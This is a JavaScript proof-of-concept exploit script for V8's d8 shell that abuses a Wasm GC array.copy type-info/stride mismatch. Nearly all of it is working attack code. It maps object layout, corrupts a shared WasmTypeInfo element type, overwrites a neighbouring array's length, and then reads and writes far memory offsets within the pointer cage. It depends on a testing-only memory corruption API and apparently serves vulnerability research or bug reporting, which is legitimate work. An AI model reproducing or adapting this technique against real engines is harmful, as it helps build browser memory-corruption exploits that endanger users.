// Test-API-only escalation probe for the V8 15.8.62.94 Wasm GC array.copy
// TypeInfo/stride mismatch. Isolated x64 d8, --sandbox-testing +
// --allow-natives-syntax, built with v8_enable_memory_corruption_api.
//
// Part 1: calibrate the real object geometry (header size, length field) and the
//         span written by one helper call.
// Part 2: flip only the shared i8 WasmTypeInfo element type to externref and aim
//         the 4-byte-per-element reference copy at the neighbour object's header,
//         keeping its Map and every other header field intact while enlarging its
//         length with bytes taken from the source array.
// Part 3: from then on use only Wasm/JS to read and write far cage offsets.

d8.file.execute('pocs/lib/wasm-module-builder.js');

if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function' ||
    typeof Sandbox.MemoryView !== 'function') {
  throw new Error('requires the sandbox-testing memory corruption API');
}

const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
const off = (o) => Sandbox.getAddressOf(o);
const r32 = (o) => memory.getUint32(o, true);
const w32 = (o, v) => memory.setUint32(o, v, true);
const r8 = (o) => memory.getUint8(o);

const LEN_SRC = 512, LEN_A = 64, LEN_B = 64, LEN_W = 65536;

const builder = new WasmModuleBuilder();
const $u8 = builder.addArray(kWasmI8, {mutability: true});
const $ref = builder.addArray(kWasmExternRef, {mutability: true});
const refT = wasmRefType($u8);

builder.addFunction('alloc_u8', makeSig([kWasmI32], [refT]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $u8])
    .exportFunc();
builder.addFunction('alloc_ref', makeSig([kWasmI32], [wasmRefType($ref)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $ref])
    .exportFunc();
builder.addFunction('copy_u8',
    makeSig([refT, kWasmI32, refT, kWasmI32, kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kExprLocalGet, 3, kExprLocalGet, 4, kGCPrefix, kExprArrayCopy,
              $u8, $u8])
    .exportFunc();
builder.addFunction('get_u8', makeSig([refT, kWasmI32], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kGCPrefix, kExprArrayGetU,
              $u8])
    .exportFunc();
builder.addFunction('set_u8', makeSig([refT, kWasmI32, kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kGCPrefix, kExprArraySet, $u8])
    .exportFunc();
builder.addFunction('len_u8', makeSig([refT], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayLen])
    .exportFunc();

const x = builder.instantiate().exports;
const src = x.alloc_u8(LEN_SRC);
const A = x.alloc_u8(LEN_A);
const B = x.alloc_u8(LEN_B);
const W = x.alloc_u8(LEN_W);
const refProbe = x.alloc_ref(1);

// Drain young generation first: after the TypeInfo flip below, GC must not run
// again (a ref-typed descriptor would walk the raw byte payloads as pointers),
// so leave the semi-space empty and allocate almost nothing after the flip.
%CollectGarbage(null);

let oSrc = off(src), oA = off(A), oB = off(B), oW = off(W), oR = off(refProbe);
function dump(o, k) { let s = ''; for (let i = 0; i < k; i += 4) s += r32(o + i) + ' '; return s.trim(); }
print('LAYOUT src=' + oSrc + ' A=' + oA + ' B=' + oB + ' W=' + oW + ' ref=' + oR);
print('FIELDS A=[' + dump(oA, 16) + '] B=[' + dump(oB, 16) + ']');

// Locate the element area and the length field from behaviour.
x.set_u8(A, 0, 0x5a);
let header = -1;
for (let h = 0; h <= 32; h++) if (r8(oA + h) === 0x5a) { header = h; break; }
let lenField = -1;
for (let k = 0; k <= 16; k += 4) if (r32(oA + k) === LEN_A) { lenField = k; break; }
print('GEOMETRY header=' + header + ' lenField=' + lenField +
      ' deltaAB=' + (oB - oA) + ' deltaBW=' + (oW - oB));
if (header < 0 || lenField < 0) throw new Error('geometry not resolved');

const mapA = r32(oA), mapB = r32(oB);
const target = oB - oA - header;
const n = Math.max(21, Math.ceil((target + lenField + 4) / 4) + 2);
print('AIM target=' + target + ' copyLength=' + n + ' spanIf4x=' + (4 * n) +
      ' sameMap=' + (mapA === mapB) + ' mapB=' + mapB);

// CONTROL: uncorrupted i8 copy of the same length must stay inside A.
for (let i = 0; i < LEN_SRC; i++) x.set_u8(src, i, 0x11);
for (let i = 0; i < LEN_A; i++) x.set_u8(A, i, 0xaa);
x.copy_u8(A, 0, src, 0, n);
let span = 0;
while (span < 400 && r8(oA + header + span) === 0x11) span++;
print('CONTROL untouched=' + (r32(oB) === mapB &&
      r32(oB + lenField) === LEN_B) + ' measuredSpan=' + span + ' n=' + n);

// Read the externref encoding and craft the source payload while the array is
// still an ordinary i8 array; tier-up and the TypeInfo flip happen afterwards so
// no recompilation or allocation can interleave with the corrupted window.
// Tagged pointer values carry the low tag bit, so a field at untagged offset N
// sits at (tagged + N - 1); read through the untagged cage offset.
print('R1 oR=' + oR + ' refMap=' + r32(oR));
const refTi = r32(r32(oR) + 0x14 - 1);
print('R2 refTi=' + refTi);
const refElem = r32(refTi + 0x8 - 1);
print('R3 refElem=' + refElem);
const ti = r32(mapA + 0x14 - 1);
print('R4 ti=' + ti);
const oldElem = r32(ti + 0x8 - 1);
print('S1 refElem=' + refElem + ' oldElem=' + oldElem + ' ti=' + ti);

const kHuge = 0x01000000;            // 16 Mi elements
const hugeLen = kHuge;               // length field is a raw int32
for (let i = 0; i < target + 16; i++) x.set_u8(src, i, 0);
print('S2 zeroed');
function put32(at, v) {
  for (let i = 0; i < 4; i++) x.set_u8(src, at + i, (v >>> (8 * i)) & 0xff);
}
put32(target, mapB);                 // keep B's Map pointer; all other copied
                                     // slots stay Smi0 so the range write
                                     // barrier only ever sees valid pointers
put32(target + lenField, hugeLen);   // enlarge only the length
print('S3 crafted target=' + target + ' mapB=' + mapB + ' huge=' + hugeLen);

%WasmTierUpFunction(x.copy_u8);
print('S4 top-tier requested for copy_u8');
w32(ti + 0x8, refElem);

print('TRIGGER reference-slot array.copy length=' + n);
x.copy_u8(A, 0, src, 0, n);

print('AFTER B=[' + dump(oB, 16) + '] mapOk=' + (r32(oB) === mapB) +
      ' lenOk=' + (r32(oB + lenField) === hugeLen));
if (r32(oB) !== mapB || r32(oB + lenField) !== hugeLen) {
  throw new Error('header hijack did not land as predicted');
}

// No MemoryView / corruptObjectField from here on: plain Wasm only.
print('WASM len_u8(B)=' + x.len_u8(B) + ' expected=' + kHuge);

const iFar = (oW - oB) + (LEN_W - 1);
const addr = oB + header + iFar;
const memVal = r8(addr);
const wasmVal = x.get_u8(B, iFar) & 0xff;
print('FAR_READ index=' + iFar + ' addr=' + addr + ' wasm=' + wasmVal +
      ' memview=' + memVal + ' match=' + (wasmVal === memVal));

const marker = (memVal + 0x41) & 0xff;
x.set_u8(B, iFar, marker);
print('FAR_WRITE addr=' + addr + ' wrote=' + marker + ' observed=' + r8(addr) +
      ' match=' + (r8(addr) === marker));

print('CEILING addresses are cage-relative compressed pointers; reach=' + kHuge +
      ' bytes; no out-of-cage access attempted');
print('DONE_NO_CRASH');